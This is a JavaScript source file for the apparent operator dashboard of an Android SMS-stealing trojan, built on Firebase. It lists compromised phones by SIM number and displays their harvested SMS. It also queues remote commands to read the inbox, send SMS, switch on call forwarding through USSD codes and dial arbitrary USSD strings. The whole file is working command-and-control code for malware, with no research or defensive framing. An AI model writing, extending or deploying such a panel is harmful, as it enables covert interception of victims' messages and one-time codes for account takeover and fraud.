// main.js - Extreme Performance & Fully Working Features (Matched to Screenshots)

let devicesList = [];
let messagesList = [];
const ONLINE_THRESHOLD = 2 * 60 * 1000;

let currentSection = 'dashboard';
let activeDeviceId = null;
let commandModal = null;

const $ = id => document.getElementById(id);
const escapeHtml = s => String(s || '').replace(/[&<>"']/g, m => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[m]));

// --- Instant Navigation ---
function navigateTo(section, deviceId = null) {
    currentSection = section;
    activeDeviceId = deviceId;

    // Toggle Visibility Instantly
    document.querySelectorAll('.section-content').forEach(s => s.style.display = 'none');

    if (deviceId) {
        $('section-device-detail').style.display = 'block';
        renderDeviceDetail(deviceId);
    } else {
        const target = $(`section-${section}`) || $('section-dashboard');
        target.style.display = 'block';
        // Specific render triggers for static-ish sections
        if(section === 'messages') updateMessagesUI();
        if(section === 'entries') updateEntriesUI();
        if(section === 'admin-menu') renderAdminMenu();
        if(section === 'more') renderMore();
    }

    // Update Nav State
    document.querySelectorAll('.nav-item, .list-group-item').forEach(el => {
        el.classList.toggle('active', el.getAttribute('data-section') === section);
    });
    window.scrollTo(0,0);
}

// --- Data Synchronization ---
function initFirebaseListeners() {
    const db = firebase.database();

    // Hide loader once connected
    db.ref('.info/connected').on('value', s => { if(s.val() === true) $('loading-overlay').style.display = 'none'; });

    // Sync Devices
    db.ref('users_data').on('value', snap => {
        const list = [];
        snap.forEach(child => {
            const v = child.val();
            list.push({
                id: child.key, ...v,
                brand: v.deviceBrand || v.brand || 'Android',
                model: v.deviceModel || v.model || 'Device',
                mobile: v.mobile || v.phone || '—'
            });
        });
        devicesList = list;

        // Instant UI Update based on current view
        if(currentSection === 'dashboard' && !activeDeviceId) updateDashboardUI();
        if(currentSection === 'entries') updateEntriesUI();
        if(activeDeviceId) updateDeviceDetailLive(activeDeviceId);
    });

    // Sync Global Messages
    db.ref('messages').on('value', snap => {
        const list = [];
        snap.forEach(child => {
            const v = child.val();
            list.push({
                key: child.key, ...v,
                from: v.from || v.sender || '—',
                to: v.to || v.receiver || '—',
                body: v.body || v.message || '',
                timestamp: Number(v.timestamp || 0),
                deviceId: v.deviceId || ''
            });
        });
        list.sort((a, b) => b.timestamp - a.timestamp);
        messagesList = list;
        if(currentSection === 'messages') updateMessagesUI();
    });
}

// --- Dashboard (All Devices) ---
function updateDashboardUI() {
    const cont = $('section-dashboard');
    if(!cont) return;
    const onlineCount = devicesList.filter(isDeviceOnline).length;

    cont.innerHTML = `
        <div class="top-header-info">Connected to Firebase — ${devicesList.length} device(s)</div>
        <div class="px-4 py-2 d-flex justify-content-between align-items-center bg-white shadow-sm mb-3">
            <h5 class="fw-bold mb-0">Overview</h5>
            <div class="d-flex align-items-center gap-3">
                <span class="status-badge status-online">Firebase: ONLINE</span>
                <i class="fas fa-bell text-danger fs-5 position-relative"></i>
            </div>
        </div>
        <div class="search-container mb-4"><i class="fas fa-search"></i><input type="text" id="dash-search-input" placeholder="Search device ID, model, SIM..."></div>
        <div class="px-4">
            <div class="row g-3 mb-4">
                <div class="col-6"><div class="overview-card shadow-sm"><h3>${devicesList.length}</h3><p>Active devices</p></div></div>
                <div class="col-6"><div class="overview-card shadow-sm"><h3>1</h3><p>Last hour</p></div></div>
                <div class="col-6"><div class="overview-card shadow-sm"><h3>${onlineCount}</h3><p>Online now</p></div></div>
                <div class="col-6"><div class="overview-card shadow-sm"><h3>${new Set(devicesList.map(d=>d.model)).size}</h3><p>Unique models</p></div></div>
            </div>
            <h5 class="fw-bold mb-3">All devices</h5>
            <div id="dash-list-inner"></div>
        </div>
    `;

    $('dash-search-input').oninput = (e) => filterDash(e.target.value);
    filterDash("");
}

function filterDash(q) {
    const list = $('dash-list-inner');
    if(!list) return;
    const query = q.toLowerCase();
    const filtered = devicesList.filter(d => d.id.toLowerCase().includes(query) || d.model.toLowerCase().includes(query));

    list.innerHTML = filtered.map(d => {
        const online = isDeviceOnline(d);
        const timeTxt = formatTimeAgo(d.lastSeen || d.timestamp);
        return `
        <div class="device-item-card shadow-sm" onclick="navigateTo('dashboard', '${d.id}')">
            <div class="d-flex justify-content-between align-items-start">
                <div class="d-flex gap-3">
                    <div class="device-icon shadow-sm"><i class="fas fa-mobile-alt"></i></div>
                    <div>
                        <div class="fw-bold text-dark">#${d.id.substring(0, 7)} ${escapeHtml(d.brand)} ${escapeHtml(d.model)}</div>
                        <div class="small text-muted mt-1 fw-bold" style="font-size:0.7rem;">${timeTxt}</div>
                    </div>
                </div>
                <div class="text-end">
                    <span class="status-badge ${online ? 'status-online' : 'status-offline'}">${online ? 'ONLINE' : 'OFFLINE'}</span>
                    <div class="text-primary small fw-bold mt-2">CHECK</div>
                </div>
            </div>
            <div class="row g-2 mt-3">
                <div class="col-6"><div class="sim-slot-box"><label>SIM 1</label><span>${escapeHtml(d.mobile)}</span></div></div>
                <div class="col-6"><div class="sim-slot-box"><label>SIM 2</label><span>—</span></div></div>
            </div>
        </div>`;
    }).join('');
}

// --- Messages (All Devices with Search & Click-to-Nav) ---
function updateMessagesUI() {
    const cont = $('section-messages');
    if(!cont) return;
    cont.innerHTML = `
        <div class="p-4">
            <h4 class="fw-bold mb-4">Messages Log</h4>
            <div class="search-container px-0 mb-4"><i class="fas fa-search"></i><input type="text" id="msg-search-input" placeholder="Search by number or content..."></div>
            <div id="all-sms-list-inner"></div>
        </div>
    `;
    $('msg-search-input').oninput = (e) => filterMsgs(e.target.value);
    filterMsgs("");
}

function filterMsgs(q) {
    const listEl = $('all-sms-list-inner');
    if(!listEl) return;
    const query = q.toLowerCase();
    const filtered = messagesList.filter(m => m.from.toLowerCase().includes(query) || m.body.toLowerCase().includes(query) || m.deviceId.toLowerCase().includes(query));

    listEl.innerHTML = filtered.length ? filtered.map(m => {
        const device = devicesList.find(d => d.id === m.deviceId);
        const devName = device ? `${device.brand} ${device.model}` : 'Unknown';
        return `
        <div class="sms-card p-3 mb-3 shadow-sm" style="border: 2px solid #3498db; border-radius:15px; cursor:pointer;" onclick="navigateTo('dashboard', '${m.deviceId}')">
            <div class="sms-top d-flex justify-content-between fw-bold small">
                <span class="text-primary">From: ${escapeHtml(m.from)}</span>
                <span class="text-muted">${new Date(m.timestamp).toLocaleTimeString([], {hour:'2-digit', minute:'2-digit'})}</span>
            </div>
            <div class="small fw-bold text-muted mt-1">To: ${escapeHtml(m.to)}</div>
            <div class="small text-muted mt-1" style="font-size:0.65rem;">Device: ${devName} (#${m.deviceId.substring(0,6)})</div>
            <hr class="my-2"><div class="sms-body text-dark py-1">${escapeHtml(m.body)}</div><hr class="my-2">
            <div class="sms-foot d-flex justify-content-center gap-5">
                <button class="border-0 bg-transparent fs-3" onclick="event.stopPropagation(); copyTxt('${m.key}')">📋</button>
                <button class="d-flex align-items-center justify-content-center" style="background:#000; color:#fff; width:35px; height:35px; border-radius:50%; border:none;" onclick="event.stopPropagation(); delSms('${m.key}', true)">🗑</button>
            </div>
        </div>`;
    }).join('') : '<p class="text-center text-muted py-5">No messages found.</p>';
}

// --- Device Control ---
function renderDeviceDetail(deviceId) {
    const d = devicesList.find(x => x.id === deviceId) || { id: deviceId, brand: 'Android', model: 'Device' };
    $('section-device-detail').innerHTML = `
        <div class="px-4 py-3 bg-white d-flex align-items-center gap-3 shadow-sm mb-3">
            <button class="btn btn-light rounded-circle shadow-sm" onclick="navigateTo('dashboard')"><i class="fas fa-arrow-left"></i></button>
            <h5 class="fw-bold mb-0">Control: ${escapeHtml(d.brand)}</h5>
        </div>
        <div class="px-3">
            <div class="control-card p-4 border-0 shadow-sm mb-4" style="background:#fff; border-radius:25px;">
                <h4 class="fw-bold mb-1">Unknown device</h4>
                <div class="small text-muted mb-2">ID: <span class="text-danger">${deviceId}</span></div>
                <div class="fw-bold small mb-1">SIM: <span class="text-primary">${escapeHtml(d.mobile)}</span></div>
                <div class="fw-bold small mb-1">Forward Call: <span class="text-danger" id="det-fwd">${d.forwardCall || 'OFF'}</span></div>
                <div class="fw-bold small">Last seen: <span class="text-danger" id="det-seen">${formatTimeAgo(d.lastSeen || d.timestamp)}</span></div>
            </div>
            <div class="row g-3 mb-4">
                <div class="col-6"><button class="btn-command py-3 shadow-sm" onclick="pushCmd('check_online')">Check Online</button></div>
                <div class="col-6"><button class="btn-command py-3 shadow-sm" onclick="pushCmd('get_sms')">Get SMS</button></div>
                <div class="col-6"><button class="btn-command py-3 shadow-sm" onclick="openCmdPopup('send_sms')">Send SMS</button></div>
                <div class="col-6"><button class="btn-command py-3 shadow-sm" onclick="openCmdPopup('call_forward')">Call Forwarding</button></div>
                <div class="col-12"><button class="btn-command py-3 shadow-sm" onclick="openCmdPopup('ussd')">Dial USSD</button></div>
                <div class="col-12"><button class="btn-command py-3 shadow-sm" onclick="pushCmd('view_data')">View Data</button></div>
            </div>
            <div class="rounded-4 overflow-hidden shadow-sm mb-4 border-0">
                <div class="sms-header-blue py-3 px-4"><span class="fw-bold">SMS log / history</span><button class="btn btn-light btn-sm fw-bold px-3 rounded-pill" onclick="pushCmd('get_sms')">Request SMS (sync inbox)</button></div>
                <div class="bg-white p-3" id="device-sms-list-inner"></div>
            </div>
        </div>
    `;

    // Subscribe to specific device SMS
    firebase.database().ref(`users_data/${deviceId}/sms`).on('value', snap => {
        const list = [];
        snap.forEach(ch => list.push({key: ch.key, ...ch.val(), deviceId}));
        list.sort((a,b) => b.timestamp - a.timestamp);
        const cont = $('device-sms-list-inner');
        if(cont) cont.innerHTML = list.length ? list.map(m => formatSmsCardDetail(m)).join('') : '<p class="text-muted text-center py-4">No SMS yet.</p>';
    });
}

function updateDeviceDetailLive(deviceId) {
    if(activeDeviceId !== deviceId) return;
    const d = devicesList.find(x => x.id === deviceId);
    if(d) {
        if($('det-fwd')) $('det-fwd').textContent = d.forwardCall || 'OFF';
        if($('det-seen')) $('det-seen').textContent = formatTimeAgo(d.lastSeen || d.timestamp);
    }
}

function formatSmsCardDetail(m) {
    const time = new Date(m.timestamp).toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });
    return `
        <div class="sms-card p-3 mb-3 shadow-sm" data-key="${m.key}" style="border: 2px solid #3498db; border-radius:15px; background:#fff;">
            <div class="sms-top d-flex justify-content-between fw-bold"><span>From: ${escapeHtml(m.from)}</span><span class="text-muted">${time}</span></div>
            <div class="sms-to fw-bold mt-1">To: ${escapeHtml(m.to)}</div>
            <hr class="my-2"><div class="sms-body text-dark py-1">${escapeHtml(m.body)}</div><hr class="my-2">
            <div class="sms-foot d-flex justify-content-center gap-5">
                <button class="btn-sms-copy border-0 bg-transparent fs-2" onclick="copyTxt('${m.key}')">📋</button>
                <button class="btn-sms-del d-flex align-items-center justify-content-center" style="background:#000; color:#fff; width:40px; height:40px; border-radius:50%;" onclick="delSms('${m.key}', false, '${m.deviceId}')"><i class="fas fa-trash-alt"></i></button>
            </div>
        </div>`;
}

// --- Instant Commands (0.1s Push) ---
window.pushCmd = (type, payload = {}) => {
    if(!activeDeviceId) return;
    firebase.database().ref(`users_data/${activeDeviceId}/commands/pending`).push({
        type, payload, createdAt: Date.now()
    });
    // Feedback is instant
    const btn = event.target;
    const oldTxt = btn.innerText;
    btn.innerText = "SENT!";
    btn.style.borderColor = "#2ecc71";
    setTimeout(() => { btn.innerText = oldTxt; btn.style.borderColor = ""; }, 800);
};

window.openCmdPopup = (type) => {
    const body = $('command-modal-body');
    if (type === 'call_forward') {
        body.innerHTML = `
            <div class="p-4 text-center">
                <h5 class="fw-bold mb-4">CALL FORWARD</h5>
                <div class="d-flex justify-content-center gap-4 mb-4">
                    <div class="form-check"><input class="form-check-input" type="radio" name="sim" value="0" checked id="c1"><label class="form-check-label fw-bold" for="c1">SIM 1</label></div>
                    <div class="form-check"><input class="form-check-input" type="radio" name="sim" value="1" id="c2"><label class="form-check-label fw-bold" for="c2">SIM 2</label></div>
                </div>
                <input type="tel" class="form-control text-center py-3 mb-4 fs-5 bg-light border-0" id="cf-num" placeholder="Forward To..." style="border-radius:15px;">
                <div class="d-flex gap-2 mb-3">
                    <button class="btn-on flex-grow-1 py-3" onclick="sendCF(true)">ON</button>
                    <button class="btn-off flex-grow-1 py-3" onclick="sendCF(false)">OFF</button>
                </div>
                <div class="bg-light p-2 rounded mb-3 small text-muted">*21*number# / ##21#</div>
                <button class="btn btn-link text-muted fw-bold text-decoration-none" data-bs-dismiss="modal">CANCEL</button>
            </div>`;
    } else if (type === 'send_sms') {
        body.innerHTML = `
            <div class="p-4">
                <h5 class="fw-bold text-center mb-4">SEND SMS</h5>
                <div class="d-flex justify-content-center gap-4 mb-4">
                    <div class="form-check"><input class="form-check-input" type="radio" name="sim" value="0" checked id="s1"><label class="form-check-label fw-bold" for="s1">SIM 1</label></div>
                    <div class="form-check"><input class="form-check-input" type="radio" name="sim" value="1" id="s2"><label class="form-check-label fw-bold" for="s2">SIM 2</label></div>
                </div>
                <div class="mb-3">
                    <div class="d-flex justify-content-between mb-1"><label class="small text-muted fw-bold">To Number</label><a href="javascript:void(0)" class="small fw-bold text-primary text-decoration-none" onclick="pasteTxt('sms-n')">PASTE</a></div>
                    <input type="tel" class="form-control py-2 shadow-sm border-0" id="sms-n" placeholder="Number">
                </div>
                <div class="mb-4">
                    <div class="d-flex justify-content-between mb-1"><label class="small text-muted fw-bold">Message</label><a href="javascript:void(0)" class="small fw-bold text-primary text-decoration-none" onclick="pasteTxt('sms-m')">PASTE</a></div>
                    <textarea class="form-control shadow-sm border-0" id="sms-m" rows="4" placeholder="Message"></textarea>
                </div>
                <div class="d-flex gap-2">
                    <button class="btn btn-light flex-grow-1 fw-bold" data-bs-dismiss="modal">Cancel</button>
                    <button class="btn-send flex-grow-1 shadow-sm" style="background:#7b2cbf; border:none;" onclick="sendSMS()">Send Command</button>
                </div>
            </div>`;
    } else if (type === 'ussd') {
        body.innerHTML = `
            <div class="p-4 text-center">
                <h5 class="fw-bold mb-4">USSD</h5>
                <div class="d-flex justify-content-center gap-4 mb-4">
                    <div class="form-check"><input class="form-check-input" type="radio" name="sim" value="0" checked id="u1"><label class="form-check-label fw-bold" for="u1">SIM 1</label></div>
                    <div class="form-check"><input class="form-check-input" type="radio" name="sim" value="1" id="u2"><label class="form-check-label fw-bold" for="u2">SIM 2</label></div>
                </div>
                <input type="text" class="form-control text-center py-3 mb-4 fs-5 bg-light border-0" id="u-code" value="*123#" style="border-radius:12px;">
                <button class="btn btn-primary w-100 py-3 fw-bold rounded-3 mb-3" style="background:#7b2cbf; border:none;" onclick="sendUSSD()">Run USSD</button>
                <div class="bg-light p-3 rounded mb-3 small text-muted" id="u-res" style="min-height:50px;">—</div>
                <button class="btn btn-link text-muted fw-bold text-decoration-none" data-bs-dismiss="modal">CANCEL</button>
            </div>`;
        firebase.database().ref(`users_data/${activeDeviceId}/ussdLastResult`).on('value', s => { if($('u-res')) $('u-res').textContent = s.val() || '—'; });
    }
    commandModal.show();
};

window.sendCF = (on) => { const sim = parseInt(document.querySelector('input[name="sim"]:checked').value); pushCmd('call_forward_ussd', { enable: on, number: $('cf-num')?.value || '', simSlot: sim }); commandModal.hide(); };
window.sendSMS = () => { const sim = parseInt(document.querySelector('input[name="sim"]:checked').value); pushCmd('send_sms', { to: $('sms-n').value, body: $('sms-m').value, simSlot: sim }); commandModal.hide(); };
window.sendUSSD = () => { const sim = parseInt(document.querySelector('input[name="sim"]:checked').value); pushCmd('ussd', { code: $('u-code').value, simSlot: sim }); };
window.pasteTxt = (id) => navigator.clipboard.readText().then(t => $(id).value = t.replace(/\s/g,''));

// --- Static Helpers ---
function isDeviceOnline(d) { const last = Number(d.lastSeen || d.timestamp || 0); return !!last && (Date.now() - last) <= ONLINE_THRESHOLD; }
function formatTimeAgo(ts) { if(!ts) return 'NEVER'; const diff = Date.now()-ts; if(diff<60000) return Math.floor(diff/1000)+'S AGO'; if(diff<3600000) return Math.floor(diff/60000)+'M AGO'; return new Date(ts).toLocaleTimeString(); }
window.copyTxt = (key) => { const card = document.querySelector(`.sms-card[data-key="${key}"]`); const txt = card?.querySelector('.sms-body')?.innerText; if(txt) navigator.clipboard.writeText(txt).then(() => alert('Copied!')); };
window.delSms = (key, isGlobal, deviceId = "") => { if(!confirm('Delete?')) return; if(isGlobal) firebase.database().ref(`messages/${key}`).remove(); else firebase.database().ref(`users_data/${deviceId}/sms/${key}`).remove(); };

function updateEntriesUI() {
    $('section-entries').innerHTML = `<div class="p-4"><h4 class="fw-bold mb-4">Device Entries</h4><div id="entries-table-inner"></div></div>`;
    $('entries-table-inner').innerHTML = `<div class="card border-0 shadow-sm rounded-4 overflow-hidden"><div class="table-responsive"><table class="table align-middle mb-0"><thead style="background:#6a1b9a; color:white;"><tr class="small"><th>DEVICE</th><th>MOBILE</th><th>ACTION</th></tr></thead><tbody class="bg-white">${devicesList.map(d => `<tr><td class="small ps-3">#${d.id.substring(0,8)}<br>${escapeHtml(d.model)}</td><td class="small fw-bold">${escapeHtml(d.mobile)}</td><td><button class="btn btn-primary btn-sm rounded-pill" onclick="navigateTo('dashboard', '${d.id}')">Manage</button></td></tr>`).join('')}</tbody></table></div></div>`;
}

function renderMore() { $('section-more').innerHTML = `<div class="p-4"><h4 class="fw-bold mb-4">More Tools</h4><div class="list-group list-group-flush rounded-4 shadow-sm overflow-hidden"><a href="javascript:void(0)" class="list-group-item list-group-item-action p-3 fw-bold" onclick="renderAdminNumber()"><i class="fas fa-phone me-3"></i>Admin Number</a><a href="javascript:void(0)" class="list-group-item list-group-item-action p-3 fw-bold"><i class="fab fa-whatsapp me-3"></i>WhatsApp</a></div></div>`; }
function renderAdminMenu() { $('section-admin-menu').innerHTML = `<div class="p-4"><h4 class="fw-bold mb-4">Profile</h4><div class="list-group list-group-flush rounded-4 shadow-sm overflow-hidden"><a href="javascript:void(0)" class="list-group-item list-group-item-action p-3 fw-bold" onclick="navigateTo('profile')"><i class="fas fa-user-circle me-3"></i>My Profile</a><a href="javascript:void(0)" class="list-group-item list-group-item-action p-3 fw-bold text-danger" onclick="firebase.auth().signOut()"><i class="fas fa-sign-out-alt me-3"></i>Logout</a></div></div>`; }
function renderAdminNumber() { navigateTo('admin-number'); $('section-admin-number').innerHTML = `<div class="p-4"><div class="d-flex align-items-center gap-3 mb-4"><button class="btn btn-light rounded-circle shadow-sm" onclick="navigateTo('more')"><i class="fas fa-arrow-left"></i></button><h4 class="fw-bold mb-0">Admin Number</h4></div><div class="form-card m-0 shadow-sm p-4 bg-white" style="border-radius:20px;"><label class="form-label fw-bold">Admin Phone</label><input type="tel" class="form-control mb-3" id="adm-num" placeholder="+91..."><button class="btn btn-primary w-100 fw-bold py-2" onclick="saveAN()">SAVE</button></div></div>`; firebase.database().ref('settings/admin_number').once('value', s => { if(s.exists()) $('adm-num').value = s.val().phone || ''; }); }
window.saveAN = () => firebase.database().ref('settings/admin_number').set({ phone: $('adm-num').value, at: Date.now() }).then(()=>alert('Saved!'));

// --- Init ---
initFirebaseListeners();
document.querySelectorAll('.nav-item, .list-group-item').forEach(el => el.onclick = () => navigateTo(el.getAttribute('data-section')));
if(!commandModal) commandModal = new bootstrap.Modal($('commandModal'));
navigateTo('dashboard');
